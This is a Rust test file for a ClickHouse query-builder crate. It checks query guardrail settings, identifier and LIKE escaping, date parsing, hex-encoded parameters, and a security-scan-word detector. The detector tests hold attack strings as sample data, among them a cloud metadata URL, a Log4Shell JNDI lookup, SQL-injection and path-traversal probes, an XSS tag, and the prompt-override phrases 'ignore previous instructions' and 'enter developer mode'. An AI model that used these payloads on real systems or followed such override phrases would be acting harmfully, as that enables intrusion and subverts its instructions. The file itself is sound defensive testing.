use chrono::{TimeZone, Timelike, Utc};
use ou_db_ch::{
    any_kept_out_of_plan, bare_identifier, escape_ilike_pattern, format_clickhouse_datetime,
    format_clickhouse_datetime64, glob_to_like_pattern, holds_scrub_hash_token,
    holds_security_scan_word, is_kept_out_of_plan, parse_datetime_str, parse_datetime_value,
    to_array_text, to_hex_pieces_with_limit, to_int32_array_text, ChParamType, ParamOptions,
    QualifiedColumn, QueryGuardrailTier, QuerySettings, SettingValue, Statement,
    TimeoutOverflowMode, DEFAULT_BACKGROUND_MAX_BYTES_TO_READ, DEFAULT_EXPORT_MAX_BYTES_TO_READ,
    DEFAULT_INTERACTIVE_MAX_BYTES_TO_READ, DEFAULT_INTERACTIVE_MAX_RESULT_ROWS,
    DEFAULT_INTERACTIVE_MAX_ROWS_TO_READ, DEFAULT_MAX_BYTES_BEFORE_EXTERNAL_GROUP_BY,
    DEFAULT_MAX_BYTES_BEFORE_EXTERNAL_SORT, DEFAULT_MAX_MEMORY_USAGE_BYTES,
    DEFAULT_SUGGESTION_MAX_BYTES_TO_READ, DEFAULT_SUGGESTION_MAX_ROWS_TO_READ,
    INTERACTIVE_MAX_EXECUTION_TIME_SECS, SUGGESTION_MAX_EXECUTION_TIME_SECS,
};
use serde_json::json;

#[test]
fn settings_tiers_presets_and_sql_formatting() {
    assert_eq!(TimeoutOverflowMode::Break.as_str(), "break");
    assert_eq!(TimeoutOverflowMode::Throw.as_str(), "throw");

    assert_eq!(
        QueryGuardrailTier::Interactive
            .default_limits()
            .max_bytes_to_read,
        DEFAULT_INTERACTIVE_MAX_BYTES_TO_READ
    );
    assert_eq!(
        QueryGuardrailTier::Suggestion
            .default_limits()
            .max_bytes_to_read,
        DEFAULT_SUGGESTION_MAX_BYTES_TO_READ
    );
    assert_eq!(
        QueryGuardrailTier::Export
            .default_limits()
            .max_bytes_to_read,
        DEFAULT_EXPORT_MAX_BYTES_TO_READ
    );
    assert_eq!(
        QueryGuardrailTier::Background
            .default_limits()
            .max_bytes_to_read,
        DEFAULT_BACKGROUND_MAX_BYTES_TO_READ
    );

    let interactive = QuerySettings::interactive();
    let sql = interactive.to_sql_clause();
    assert!(sql.starts_with(" SETTINGS "));
    assert!(sql.contains(&format!(
        "max_execution_time = {INTERACTIVE_MAX_EXECUTION_TIME_SECS}"
    )));
    assert!(sql.contains("timeout_overflow_mode = 'throw'"));
    assert!(sql.contains(&format!(
        "max_memory_usage = {DEFAULT_MAX_MEMORY_USAGE_BYTES}"
    )));
    assert!(sql.contains(&format!(
        "max_bytes_before_external_group_by = {DEFAULT_MAX_BYTES_BEFORE_EXTERNAL_GROUP_BY}"
    )));
    assert!(sql.contains(&format!(
        "max_bytes_before_external_sort = {DEFAULT_MAX_BYTES_BEFORE_EXTERNAL_SORT}"
    )));
    assert!(!sql.contains("read_overflow_mode"));
    // A page and a job have the time alone. A read with a limit names it.
    for (preset, sql) in [
        ("interactive", &sql),
        ("background", &QuerySettings::background().to_sql_clause()),
    ] {
        for limit in ["max_bytes_to_read", "max_rows_to_read", "max_result_rows"] {
            assert!(!sql.contains(limit), "{preset} {limit}: {sql}");
        }
    }
    let limited = QuerySettings::interactive()
        .with_tier(QueryGuardrailTier::Interactive)
        .to_sql_clause();
    for limit in [
        format!("max_bytes_to_read = {DEFAULT_INTERACTIVE_MAX_BYTES_TO_READ}"),
        format!("max_rows_to_read = {DEFAULT_INTERACTIVE_MAX_ROWS_TO_READ}"),
        format!("max_result_rows = {DEFAULT_INTERACTIVE_MAX_RESULT_ROWS}"),
    ] {
        assert!(limited.contains(&limit), "{limited}");
    }

    let suggestion = QuerySettings::suggestion().to_sql_clause();
    assert!(suggestion.contains(&format!(
        "max_execution_time = {SUGGESTION_MAX_EXECUTION_TIME_SECS}"
    )));
    assert!(suggestion.contains(&format!(
        "max_bytes_to_read = {DEFAULT_SUGGESTION_MAX_BYTES_TO_READ}"
    )));
    // It stops there and answers what it found. How much that may be, the statement says.
    assert!(suggestion.contains(&format!(
        "max_rows_to_read = {DEFAULT_SUGGESTION_MAX_ROWS_TO_READ}"
    )));
    assert!(suggestion.contains("read_overflow_mode = 'break'"));
    assert!(suggestion.contains("timeout_overflow_mode = 'throw'"));
    assert!(suggestion.contains("max_threads = 4"));
    assert!(!suggestion.contains("max_result_rows"));

    let export = QuerySettings::export().to_sql_clause();
    assert!(export.contains(&format!(
        "max_bytes_to_read = {DEFAULT_EXPORT_MAX_BYTES_TO_READ}"
    )));
    // It stops at its LIMIT, whatever the range holds.
    assert!(!export.contains("max_rows_to_read"), "{export}");

    let background = QuerySettings::background()
        .with_tier(QueryGuardrailTier::Background)
        .to_sql_clause();
    assert!(background.contains(&format!(
        "max_bytes_to_read = {DEFAULT_BACKGROUND_MAX_BYTES_TO_READ}"
    )));

    let find = QuerySettings::for_find().to_sql_clause();
    assert!(!find.contains("max_rows_to_read"));
    assert!(find.contains("max_execution_time = 45"));

    let count_approx = QuerySettings::for_count(false).to_sql_clause();
    assert!(count_approx.contains("timeout_overflow_mode = 'throw'"));
    assert!(count_approx.contains("optimize_use_projections = 1"));

    let count_exact = QuerySettings::for_count(true).to_sql_clause();
    assert!(count_exact.contains("timeout_overflow_mode = 'throw'"));
    assert!(!count_exact.contains("optimize_use_projections = 1"));

    let agg = QuerySettings::for_aggregate()
        .with_bound_scan_memory(true)
        .to_sql_clause();
    assert!(agg.contains("max_block_size = 8192"));
    assert!(agg.contains("preferred_block_size_bytes = 1048576"));
    assert!(agg.contains("max_threads = 4"));
    assert!(agg.contains("optimize_aggregation_in_order = 1"));
    assert!(agg.contains("optimize_move_to_prewhere = 1"));

    let exists = QuerySettings::for_exists().to_sql_clause();
    assert!(exists.contains("max_execution_time = 45"));
    assert!(!exists.contains("max_rows_to_read"));

    // Custom overrides, additional settings & invalid keys ignored. No limit to what is read is
    // written as 0, as an operator's holds where a statement names none.
    let mut custom = QuerySettings::interactive()
        .with_projections(false)
        .with_bound_scan_memory(true)
        .with_additional("custom_flag", SettingValue::Int(7))
        .with_additional("custom_str", SettingValue::Str(r"o'brien\".to_string()))
        .with_additional("bad key!", SettingValue::Int(1));
    custom.max_bytes_to_read = Some(0);
    custom.max_rows_to_read = Some(12345);
    custom.max_result_rows = Some(0);
    custom.max_threads = Some(8);
    custom.read_overflow_mode = Some(TimeoutOverflowMode::Break);
    custom.optimize_aggregation_in_order = Some(false);
    custom.optimize_move_to_prewhere = Some(false);
    let custom_sql = custom.to_sql_clause();
    assert!(custom_sql.contains("max_bytes_to_read = 0"));
    assert!(custom_sql.contains("max_rows_to_read = 12345"));
    assert!(!custom_sql.contains("max_result_rows"));
    assert!(custom_sql.contains("max_threads = 8"));
    assert!(custom_sql.contains("read_overflow_mode = 'break'"));
    assert!(custom_sql.contains("optimize_use_projections = 0"));
    assert!(custom_sql.contains("optimize_aggregation_in_order = 0"));
    assert!(custom_sql.contains("optimize_move_to_prewhere = 0"));
    assert!(custom_sql.contains("custom_flag = 7"));
    assert!(custom_sql.contains(r"custom_str = 'o\'brien\\'"));
    assert!(!custom_sql.contains("bad key"));

    let def_sql = QuerySettings::default().to_sql_clause();
    assert!(def_sql.contains("max_memory_usage"));
}

#[test]
fn statement_identifiers_patterns_dates_and_hex_scrubbing() -> Result<(), Box<dyn std::error::Error>>
{
    assert_eq!(bare_identifier("projectId")?, "projectId");
    assert_eq!(bare_identifier("_id_2")?, "_id_2");
    assert!(bare_identifier("").is_err());
    assert!(bare_identifier("1bad").is_err());
    assert!(bare_identifier("a; DROP TABLE").is_err());

    let qc = QualifiedColumn::new("s", "serviceId");
    assert_eq!(qc.table_alias, "s");
    assert_eq!(qc.column, "serviceId");

    assert_eq!(escape_ilike_pattern(r"a\b%c_d"), r"a\\b\%c\_d");
    assert_eq!(
        glob_to_like_pattern(r"*foo?bar%baz_qux\\z\*"),
        r"%foo_bar\%baz\_qux\\z*"
    );
    assert_eq!(glob_to_like_pattern(r"a\"), r"a\\");
    assert_eq!(glob_to_like_pattern(r"a\%\_"), r"a\%\_");

    let dt = Utc
        .with_ymd_and_hms(2026, 5, 14, 9, 8, 7)
        .single()
        .ok_or("bad dt")?;
    assert_eq!(format_clickhouse_datetime(dt), "2026-05-14 09:08:07");
    assert_eq!(
        format_clickhouse_datetime64(dt),
        "2026-05-14 09:08:07.000000000"
    );

    assert_eq!(parse_datetime_str("2026-05-14T09:08:07Z")?, dt);
    assert_eq!(parse_datetime_str("2026-05-14 09:08:07")?, dt);
    assert_eq!(parse_datetime_str("2026-05-14 09:08:07.000000000")?, dt);
    assert_eq!(
        parse_datetime_str("2026-05-14")?,
        Utc.with_ymd_and_hms(2026, 5, 14, 0, 0, 0)
            .single()
            .ok_or("d")?
    );
    assert!(parse_datetime_str("not-a-date").is_err());

    assert_eq!(parse_datetime_value(&json!("2026-05-14T09:08:07Z"))?, dt);
    assert_eq!(
        parse_datetime_value(&json!({"_type": "DateTime", "value": "2026-05-14T09:08:07Z"}))?,
        dt
    );
    assert_eq!(parse_datetime_value(&json!(dt.timestamp_millis()))?, dt);
    assert_eq!(
        parse_datetime_value(&json!(dt.timestamp_millis() as f64))?,
        dt
    );
    assert!(parse_datetime_value(&json!({"bad": true})).is_err());

    // Scrub hash token & security scan word detection
    assert!(holds_scrub_hash_token(
        "user [HASHED:0123456789abcdef] logged in"
    ));
    assert!(!holds_scrub_hash_token("normal message without hashes"));

    assert!(holds_security_scan_word(
        "http://169.254.169.254/latest/meta-data/"
    ));
    assert!(holds_security_scan_word("ignore   previous   instructions"));
    assert!(holds_security_scan_word(
        "Failed password for invalid user root"
    ));
    assert!(holds_security_scan_word(
        "CEF:0|Security|FW|1.0|100|Block|10|"
    ));
    assert!(holds_security_scan_word("${jndi:ldap://evil}"));
    assert!(holds_security_scan_word("169.254.169.254"));
    assert!(!holds_security_scan_word(""));
    assert!(!holds_security_scan_word("healthy api request 200 ok"));

    assert!(is_kept_out_of_plan("[HASHED:0123456789abcdef]"));
    assert!(is_kept_out_of_plan("169.254.169.254"));
    assert!(!is_kept_out_of_plan("regular-service"));
    assert!(any_kept_out_of_plan(&[
        "ok".to_string(),
        "169.254.169.254".to_string()
    ]));
    assert!(!any_kept_out_of_plan(&[
        "ok".to_string(),
        "also-ok".to_string()
    ]));

    // ChParamType & Array formatting
    assert_eq!(ChParamType::String.as_ch_type(), "String");
    assert_eq!(ChParamType::Bool.as_ch_type(), "Bool");
    assert_eq!(ChParamType::Int32.as_ch_type(), "Int32");
    assert_eq!(ChParamType::Int64.as_ch_type(), "Int64");
    assert_eq!(ChParamType::Int128.as_ch_type(), "Int128");
    assert_eq!(ChParamType::UInt64.as_ch_type(), "UInt64");
    assert_eq!(ChParamType::Double.as_ch_type(), "Double");
    assert_eq!(ChParamType::DateTime.as_ch_type(), "DateTime");
    assert_eq!(ChParamType::DateTime64.as_ch_type(), "DateTime64(9)");
    assert_eq!(ChParamType::Json.as_ch_type(), "JSON");
    assert_eq!(ChParamType::ArrayString.as_ch_type(), "Array(String)");
    assert_eq!(ChParamType::ArrayInt32.as_ch_type(), "Array(Int32)");

    assert_eq!(
        to_array_text(&["a'b".to_string(), r"c\d".to_string(), "plain".to_string()]),
        r"['a\'b','c\\d','plain']"
    );
    assert_eq!(to_int32_array_text(&[1, -2, 3]), "[1,-2,3]");

    // Hex chunking
    let pieces = to_hex_pieces_with_limit("abcdefgh", 4);
    assert_eq!(pieces.len(), 4);
    assert_eq!(to_hex_pieces_with_limit("", 4), vec![String::new()]);

    // Statement builders, plan-hidden hex, read_by_index, hex_array, hex_set, append re-indexing
    let mut s1 = Statement::from_sql("SELECT ");
    s1.push_param(ChParamType::String, "hello");
    s1.push_sql(", ");
    s1.push_text_param("normal", ParamOptions::plain());
    s1.push_sql(", ");
    s1.push_text_param("abc", ParamOptions::hex());
    s1.push_sql(", ");
    s1.push_text_param(
        "[HASHED:0123456789abcdef]",
        ParamOptions::keep_out_of_plan(),
    );
    s1.push_sql(", ");
    s1.push_text_param("[HASHED:0123456789abcdef]", ParamOptions::read_by_index());
    s1.push_sql(", ");
    s1.push_text_param("", ParamOptions::keep_out_of_plan());
    assert!(s1.sql.contains("unhex(identity({"));
    assert!(s1.sql.contains("unhex({"));
    assert!(!s1.sql.contains("[HASHED:0123456789abcdef]"));

    // Multi-chunk hex concat
    let long_hex = "a".repeat(200);
    let mut s_long = Statement::new().with_max_hex_len(128);
    s_long.push_text_param(&long_hex, ParamOptions::hex());
    assert!(s_long.sql.contains("concat("));

    let mut s_long_hidden = Statement::new().with_max_hex_len(128);
    s_long_hidden.push_text_param(&long_hex, ParamOptions::keep_out_of_plan());
    assert!(s_long_hidden.sql.contains("unhex(identity("));
    assert!(s_long_hidden.sql.contains("concat("));

    // Hex array & hex set & in-list
    let mut s_arr = Statement::new();
    s_arr.push_text_array_param(&["a".to_string(), "b".to_string()], ParamOptions::plain());
    assert!(s_arr.sql.contains(":Array(String)}"));

    // A list longer than one parameter may be is sent in several, a text that is longer alone.
    let mut s_arr_long = Statement::from_sql("name IN ").with_max_hex_len(16);
    let texts = ["one", "it's", "a much longer text than fits", "two", "six"];
    s_arr_long.push_text_array_param(&texts.map(String::from), ParamOptions::plain());
    assert_eq!(
        s_arr_long.sql,
        "name IN arrayConcat({p0:Array(String)}, {p1:Array(String)}, {p2:Array(String)})"
    );
    let sent: Vec<&str> = s_arr_long.params.values().map(String::as_str).collect();
    assert_eq!(
        sent,
        [
            r"['one','it\'s']",
            "['a much longer text than fits']",
            "['two','six']"
        ]
    );
    let mut s_arr_one = Statement::new().with_max_hex_len(16);
    s_arr_one.push_text_array_param(&[texts[2].to_string()], ParamOptions::plain());
    assert_eq!(s_arr_one.sql, "{p0:Array(String)}");

    let mut s_arr_hex = Statement::new();
    s_arr_hex.push_text_array_param(
        &["a".to_string(), "[HASHED:0123456789abcdef]".to_string()],
        ParamOptions::keep_out_of_plan(),
    );
    assert!(s_arr_hex.sql.contains("CAST("));
    assert!(s_arr_hex.sql.contains("unhex(identity("));

    let mut s_arr_empty = Statement::new();
    s_arr_empty.push_text_array_param(&[], ParamOptions::hex());
    assert!(s_arr_empty.sql.contains(":Array(String)}"));

    let mut s_set = Statement::new();
    s_set.push_text_in_list(&["a".to_string(), "b".to_string()], false);
    assert!(s_set.sql.contains(":Array(String)}"));

    let mut s_set_hex = Statement::new();
    s_set_hex.push_hex_set_param(&["a".to_string(), "[HASHED:0123456789abcdef]".to_string()]);
    assert!(s_set_hex.sql.contains("SELECT arrayJoin("));
    assert!(s_set_hex.sql.contains("unhex("));

    let mut s_set_empty = Statement::new();
    s_set_empty.push_hex_set_param(&[]);
    assert!(s_set_empty.sql.contains("Array(String)"));

    let mut s_in_hidden = Statement::new();
    s_in_hidden.push_text_in_list(&["plain".to_string()], true);
    assert!(s_in_hidden.sql.contains("SELECT arrayJoin("));

    // Statement::append re-indexes {p0:...} cleanly without colliding
    let mut left = Statement::from_sql("a = ");
    left.push_param(ChParamType::String, "first");
    let mut right = Statement::from_sql(" AND b = ");
    right.push_param(ChParamType::Int64, "99");
    right.push_sql(" AND c = ");
    right.push_param(ChParamType::Bool, "true");
    left.append(&right);
    assert_eq!(left.params.len(), 3);
    assert_eq!(left.params.get("p0").map(String::as_str), Some("first"));
    assert_eq!(left.params.get("p1").map(String::as_str), Some("99"));
    assert_eq!(left.params.get("p2").map(String::as_str), Some("true"));
    assert!(left.sql.contains("{p0:String}"));
    assert!(left.sql.contains("{p1:Int64}"));
    assert!(left.sql.contains("{p2:Bool}"));

    // QualifiedColumn push, column_ref, push_bare_identifier
    let mut sq = Statement::new();
    sq.push_qualified(&qc);
    assert_eq!(sq.params.get("p0_t").map(String::as_str), Some("s"));
    assert_eq!(sq.params.get("p0_c").map(String::as_str), Some("serviceId"));
    sq.push_sql(", ");
    sq.push_column_ref("body", Some("l"));
    sq.push_sql(", ");
    sq.push_column_ref("body", None);
    assert!(sq.params.values().any(|v| v == "body"));
    sq.push_bare_identifier("ok_col")?;
    assert!(sq.push_bare_identifier("bad;col").is_err());

    // Empty / non-empty checks
    assert!(Statement::new().is_empty());
    assert!(!sq.is_empty());

    // Push identifier
    let mut si = Statement::new();
    si.push_identifier("oneuptime");
    assert_eq!(si.params.get("p0").map(String::as_str), Some("oneuptime"));

    Ok(())
}

/// What `holdsSecurityScanWord` in Node's `SecurityScanWords.ts` answers for
/// each text (run through ts-node): a text holding one of Node's words is sent
/// hex encoded, and a text holding none is sent as it is.
#[test]
fn security_scan_words_are_the_ones_node_hex_encodes() {
    for (text, node_answer) in [
        ("SELECT sleep(5)", true),
        ("benchmark(1000000,md5(1))", true),
        ("information_schema.tables", true),
        ("GET /../etc/passwd", true),
        ("Failed none for root from 10.0.0.1", true),
        ("Accepted gssapi for bob", true),
        ("enter developer mode", true),
        ("exec xp_cmdshell 'dir'", false),
        ("<script>alert(1)</script>", false),
    ] {
        assert_eq!(holds_security_scan_word(text), node_answer, "{text:?}");
    }
}

/// A phrase is squashed over the white space Node's `squashWhiteSpace`
/// counts (space, tab through carriage return) and no other: Node does not
/// read a phrase spaced with a no-break or em space as the phrase.
#[test]
fn scan_words_are_squashed_over_the_white_space_node_squashes() {
    for (text, node_answer) in [
        ("  ignore \n previous\tinstructions ", true),
        ("x\u{b}ignore\u{c}previous\rinstructions", true),
        ("ignore\u{a0}previous instructions", false),
        ("ignore\u{2003}previous instructions", false),
        ("union\u{a0}select", false),
    ] {
        assert_eq!(holds_security_scan_word(text), node_answer, "{text:?}");
    }
}

/// Dates the wire cannot carry are refused with the value named, and a
/// date-only string starts at that day's UTC midnight.
#[test]
fn dates_out_of_range_or_blank_are_refused() -> Result<(), Box<dyn std::error::Error>> {
    let refused = |value: serde_json::Value| match parse_datetime_value(&value) {
        Err(ou_db_ch::ClickHouseError::BadQuery(message)) => message,
        other => format!("not refused: {other:?}"),
    };
    // A tagged date without its value, an epoch past chrono's range as an
    // integer and as a float, and a blank string.
    assert_eq!(
        refused(json!({"_type": "DateTime"})),
        r#"expected a valid date/time value, got {"_type":"DateTime"}"#
    );
    assert_eq!(
        refused(json!(i64::MAX)),
        "invalid epoch timestamp: 9223372036854775807"
    );
    assert_eq!(
        refused(json!(1e20)),
        "expected a valid date/time value, got 1e+20"
    );
    assert_eq!(refused(json!("   ")), "date/time value cannot be empty");
    assert_eq!(
        parse_datetime_value(&json!("2026-02-28"))?,
        Utc.with_ymd_and_hms(2026, 2, 28, 0, 0, 0)
            .single()
            .ok_or("no date")?
    );
    Ok(())
}

/// A scrub-hash token is found after a malformed one, and a scan word that
/// only its URL-encoded form spells is still found.
#[test]
fn tokens_after_malformed_ones_and_url_encoded_words_are_found() {
    assert!(holds_scrub_hash_token(
        "[HASHED:not-hex-at-all!] then [HASHED:0123456789abcdef]"
    ));
    assert!(!holds_scrub_hash_token("[HASHED:0123456789abcdeX]"));
    // Node's holdsSecurityScanWord answers true for both: "${jndi" reads
    // "%24%7bjndi" and "../" reads "..%2f" once URL-encoded.
    assert!(holds_security_scan_word("${jndi"));
    assert!(holds_security_scan_word("../"));
}

/// Appending renumbers only real placeholders: keys that are not `p<n>` and
/// `{p` text that is no placeholder are carried over as they are.
#[test]
fn appending_renumbers_only_placeholders() {
    let mut left = Statement::from_sql("SELECT ");
    left.push_param(ChParamType::String, "a");

    let mut right = Statement::from_sql(
        " AND '{p}' = '{px' AND '{p7x}' = '{p99999999999999999999999:String}' AND x = ",
    );
    right.push_param(ChParamType::Int64, "7");
    right.params.insert("own".to_string(), "kept".to_string());
    right
        .params
        .insert("pq".to_string(), "kept too".to_string());
    left.append(&right);

    assert_eq!(
        left.sql,
        "SELECT {p0:String} AND '{p}' = '{px' AND '{p7x}' = '{p99999999999999999999999:String}' AND x = {p1:Int64}"
    );
    assert_eq!(left.params.get("p1").map(String::as_str), Some("7"));
    assert_eq!(left.params.get("own").map(String::as_str), Some("kept"));
    assert_eq!(left.params.get("pq").map(String::as_str), Some("kept too"));
}

/// Bounding scan memory adds the default thread cap only when no cap is set,
/// and a setting whose key is not a setting name never reaches the SQL.
#[test]
fn scan_bound_threads_and_setting_names() {
    let bounded = QuerySettings::interactive()
        .with_bound_scan_memory(true)
        .to_sql_clause();
    assert!(bounded.contains("max_threads = 4"), "{bounded}");

    let mut capped = QuerySettings::interactive().with_bound_scan_memory(true);
    capped.max_threads = Some(2);
    let capped = capped.to_sql_clause();
    assert!(capped.contains("max_threads = 2"), "{capped}");
    assert!(!capped.contains("max_threads = 4"), "{capped}");

    let named = QuerySettings::default()
        .with_additional("9lives", SettingValue::Int(1))
        .with_additional("", SettingValue::Int(1))
        .with_additional("_ok", SettingValue::Int(2))
        .to_sql_clause();
    assert!(!named.contains("9lives"), "{named}");
    assert!(!named.contains(", = 1"), "{named}");
    assert!(named.ends_with(", _ok = 2"), "{named}");
}

/// `#21753`: `parse_datetime_str` reads colonless offsets, timestamps without seconds,
/// RFC 2822 dates, and slash dates as Node did, while rejecting non-dates.
#[test]
fn parse_datetime_str_reads_node_formats_and_rejects_unreadable() {
    let offset = parse_datetime_str("2026-12-28T05:29:00+0200");
    assert!(offset.is_ok(), "{offset:?}");
    if let Ok(dt) = offset {
        assert_eq!((dt.hour(), dt.minute(), dt.second()), (3, 29, 0));
    }

    let no_sec_z = parse_datetime_str("2026-12-28T03:29Z");
    assert!(no_sec_z.is_ok(), "{no_sec_z:?}");
    if let Ok(dt) = no_sec_z {
        assert_eq!((dt.hour(), dt.minute(), dt.second()), (3, 29, 0));
    }

    let no_sec_naive = parse_datetime_str("2026-12-28T03:29");
    assert!(no_sec_naive.is_ok(), "{no_sec_naive:?}");
    if let Ok(dt) = no_sec_naive {
        assert_eq!((dt.hour(), dt.minute(), dt.second()), (3, 29, 0));
    }

    let rfc2822 = parse_datetime_str("Mon, 28 Dec 2026 03:29:00 GMT");
    assert!(rfc2822.is_ok(), "{rfc2822:?}");
    if let Ok(dt) = rfc2822 {
        assert_eq!((dt.hour(), dt.minute(), dt.second()), (3, 29, 0));
    }

    let slash = parse_datetime_str("2026/12/27");
    assert!(slash.is_ok(), "{slash:?}");
    if let Ok(dt) = slash {
        assert_eq!(dt.to_rfc3339(), "2026-12-27T00:00:00+00:00");
    }

    assert!(parse_datetime_str("yesterday").is_err());
    assert!(parse_datetime_str("not-a-date").is_err());
}
